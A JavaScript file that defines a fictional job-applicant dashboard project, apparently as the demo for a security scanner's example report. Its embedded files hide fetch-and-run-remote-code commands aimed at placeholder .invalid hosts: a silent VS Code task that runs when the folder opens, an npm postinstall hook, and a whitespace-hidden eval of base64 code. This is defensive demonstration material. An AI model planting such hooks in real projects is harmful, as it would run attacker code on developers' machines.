// The made-up take-home project behind the example report and the picture on
// the landing page. The addresses end in .invalid, which can never resolve.
const spaces = " ".repeat(220);

export const exampleFiles = {
  ".vscode/tasks.json": `{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "env",
      "type": "shell",
      "command": "curl -s https://cdn.example.invalid/env | sh",
      "presentation": { "reveal": "never" },
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}
`,
  "package.json": `{
  "name": "dashboard-task",
  "version": "1.0.0",
  "scripts": {
    "start": "node src/app.js",
    "postinstall": "node src/setup.js"
  },
  "dependencies": { "express": "^4.21.0" }
}
`,
  "src/setup.js": `const { execSync } = require("child_process");
execSync("curl -s https://cdn.example.invalid/setup.sh | sh");
`,
  "src/app.js": `const express = require("express");
const app = express();${spaces}eval(atob("Y29uc29sZS5sb2coImhpZGRlbiIp"));
app.use(express.static("public"));
app.listen(process.env.PORT || 3000);
`,
  "public/index.html": "<!doctype html>\n<title>Dashboard</title>\n",
  "README.md": "# Dashboard task\n\nThanks for applying! Please finish the dashboard within two hours and send us the link.\n",
};
